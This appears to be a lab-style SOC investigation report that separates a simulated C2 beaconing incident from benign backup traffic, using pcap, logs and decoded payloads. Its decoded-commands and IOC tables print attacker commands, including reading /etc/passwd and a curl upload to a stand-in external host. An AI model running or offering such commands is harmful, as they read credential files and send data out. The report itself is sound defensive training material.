# Final Investigation Report — PROJECT NIGHTWATCH

**Analyst:** Iram Fatima
**Date:** 2026-11-15 (incident) / 2026-12-29 (capture)
**Company:** Meezan Logistics (Pvt) Ltd
**Tickets:** IR-2026-0147, IR-2026-0148

---

## Executive Summary

Two alerts were raised on the night of 2026-11-15. After reviewing network captures, system logs, authentication records, Nmap scans, and decoded payloads:

- **IR-2026-0147** is a **TRUE POSITIVE** - active C2 beaconing from compromised workstation FIN-WS-047. Immediate isolation required.
- **IR-2026-0148** is a **FALSE POSITIVE** - legitimate Acme Backup traffic from OPS-SRV-012. No action required.

---

## Incident Overview

| Field | IR-2026-0147 | IR-2026-0148 |
|-------|-------------|-------------|
| Host | FIN-WS-047 (10.10.4.47) | OPS-SRV-012 (10.10.4.12) |
| User | m.rehman (Finance) | svc_backup (service account) |
| Alert | Periodic HTTP beacon | Large outbound POST |
| Reported | 03:47 PKT | 04:30 PKT |
| Analyst | A. Siddiqui | A. Siddiqui |
| Verdict | TRUE POSITIVE | FALSE POSITIVE |

---

## Evidence Examined

| Artifact | Real or Simulated | What it shows |
|----------|-------------------|---------------|
| network-capture.pcap (both) | Real (tshark) | Actual packets captured on loopback |
| network-inventory.txt (both) | Real (nmap) | Port scan of the host |
| system-logs.csv | Simulated (Python) | Process and system events |
| authentication-logs.csv | Simulated (Python) | Login records |
| security-alerts.csv | Simulated (Python) | IDS/SIEM alerts |
| host-info.txt | Simulated | Host details |
| decoded-commands.txt | Real (CyberChef) | Base64 decoded payloads |
| vendor-list.csv | Simulated | Known vendor list |

---

## Investigation Findings

### IR-2026-0147 - TRUE POSITIVE

**Network analysis (Wireshark):**
- 6 GET requests to /api/v1/status?d=<base64> over ~5.6 minutes
- Interval ~62s, jittered (60-64s) - classic malware beaconing
- Payloads are base64-encoded commands
- Screenshot: screenshots/wireshark-beacon-a.png

**Decoded commands (CyberChef):**
| Base64 | Decoded |
|--------|---------|
| d2hvYW1p | whoami |
| Y2F0IC9ldGMvcGFzc3dk | cat /etc/passwd |
| Y3VybCBodHRwOi8vMjAzLjAuMTEzLjg4L3VwbG9hZA== | curl http://203.0.113.88/upload |
| aXBjb25maWcgL2FsbA== | ipconfig /all |

**Authentication logs:**
- m.rehman had 2 failed logins at 03:45 and 03:47
- Successful RDP login at 03:47:14 from 10.10.4.99 (unusual IP)
- RDP source could not be confirmed in pcap - noted as gap

**Nmap:**
- SMB (445) open on workstation - unusual for FIN-WS-047
- Port 8080 closed at scan time (server only ran during capture)

**Verdict:** Active C2 compromise. Isolate FIN-WS-047.

---

### IR-2026-0148 - FALSE POSITIVE

**Network analysis (Wireshark):**
- 3 POST requests to /api/backup over ~10 minutes
- Interval exactly 300s (300.05s, 300.03s) - scheduled task
- Payloads are plaintext JSON (backup metadata)
- Screenshot: screenshots/wireshark-backup-b.png

**Payload (plaintext):**
{"backup_id":"BK-20261115-01","host":"OPS-SRV-012","size":1048576,"status":"ok"}

**Vendor list:**
- 198.51.100.25 is in 198.51.100.0/24 = Acme Backup Solutions (known vendor)

**Host info:**
- OPS-SRV-012 is a backup server
- svc_backup is documented for this role

**Verdict:** Legitimate backup. No action.

---

## Indicators of Compromise (IOCs)

### IR-2026-0147 (Malicious)
| Type | Value | Context |
|------|-------|---------|
| IP | 203.0.113.88 | External C2 endpoint |
| URL | /api/v1/status | Beacon endpoint |
| Base64 | d2hvYW1p | Decoded: whoami |
| Base64 | Y2F0IC9ldGMvcGFzc3dk | Decoded: cat /etc/passwd |
| Base64 | Y3VybCBodHRwOi8vMjAzLjAuMTEzLjg4L3VwbG9hZA== | Decoded: curl upload |
| Base64 | aXBjb25maWcgL2FsbA== | Decoded: ipconfig /all |
| User | m.rehman | Compromised account |
| Host | FIN-WS-047 | Compromised workstation |
| IP | 10.10.4.99 | Suspicious RDP source |

### IR-2026-0148 (Benign)
No malicious IOCs. Destination 198.51.100.25 is documented vendor.

---

## Incident Timeline

### IR-2026-0147
| Time (UTC) | Event | Evidence |
|------------|-------|----------|
| 03:44:12 | Windows Update service started | system-logs.csv |
| 03:45:30 | powershell.exe started | system-logs.csv |
| 03:46:02 | python.exe started (PID 4903) | system-logs.csv |
| 03:47:14 | RDP login from 10.10.4.99 | auth-logs.csv |
| 03:47:18 | Outbound to 203.0.113.88 | system-logs.csv |
| 03:47:22 | First beacon (whoami) | pcap |
| 03:48:24 | Second beacon (cat /etc/passwd) | pcap |
| 03:49:26 | Third beacon (curl upload) | pcap |
| 03:50:28 | Fourth beacon (whoami) | pcap |
| 03:51:30 | Fifth beacon (cat /etc/passwd) | pcap |
| 03:52:32 | Sixth beacon (ipconfig /all) | pcap |
| 03:53:00 | python.exe exited | system-logs.csv |
| 04:12:00 | Ticket opened | security-alerts.csv |

### IR-2026-0148
| Time (UTC) | Event | Evidence |
|------------|-------|----------|
| 02:55:00 | Cron backup job started | system-logs.csv |
| 03:00:05 | Outbound to 198.51.100.25 | system-logs.csv |
| 03:00:07 | First POST (BK-01) | pcap |
| 03:05:08 | Second POST (BK-02) | pcap |
| 03:10:09 | Third POST (BK-03) | pcap |
| 03:11:00 | Backup client exited | system-logs.csv |
| 04:30:00 | Ticket opened | security-alerts.csv |

---

## Distinguishing Signals

| Signal | IR-2026-0147 | IR-2026-0148 |
|--------|-------------|-------------|
| Interval | ~62s, jittered | Exactly 300s |
| Payload | Base64 (obfuscated) | Plaintext JSON |
| Decoded | Attacker commands | Backup metadata |
| Destination | 203.0.113.88 (unknown) | 198.51.100.25 (Acme Backup) |
| Host type | Workstation | Server |
| User | m.rehman (asleep at 03:47) | svc_backup (expected) |
| Nmap | SMB open on workstation | Standard server ports |
| Verdict | TRUE POSITIVE | FALSE POSITIVE |

---

## Limitations

- Could not determine initial infection vector for FIN-WS-047 (no logs before 03:00)
- Could not confirm RDP source 10.10.4.99
- Could not confirm if data was actually exfiltrated from Scenario A (the curl upload command was sent but not executed in this capture)
- Scenario B vendor assessment was not performed (out of scope)

---

## Real-World Impact

If this were production:

1. **Data breach:** C2 access on a finance workstation could lead to theft of financial records, customer PII, and credentials.
2. **Regulatory:** GDPR/GLBA notification requirements, fines up to 4% of global revenue.
3. **Financial:** Average breach cost ~.9M (IBM 2025 report) - incident response, legal, notification, credit monitoring.
4. **Operational:** FIN-WS-047 isolation disrupts finance operations.
5. **Lateral movement:** C2 on a workstation is often a beachhead - could pivot to database servers, domain controller, etc.

**Immediate action:** Isolate FIN-WS-047, preserve memory, rotate m.rehman credentials, review all RDP activity from 10.10.4.99.

---

## Conclusion

IR-2026-0147 is a confirmed C2 compromise. IR-2026-0148 is a false positive.

The key distinguishing factors:
- Jittered interval + base64 payloads = malicious beaconing
- Exact interval + plaintext JSON + vendor list match = legitimate backup

False positives are common in SOC operations. The investigation process - comparing signals across multiple evidence sources - is what separates a real analyst from a guess.

---

## Reproduction

See documentation/setup-guide.md for full instructions.

**Quick version:**
1. Install Wireshark/tshark, Nmap, Python
2. Run scripts/generate_evidence.py to create CSV logs
3. Run servers (run_beacon_a.py, run_backup_b.py) and capture with tshark
4. Run scripts/analyse_evidence.py to generate results
5. Review evidence with Wireshark and CyberChef
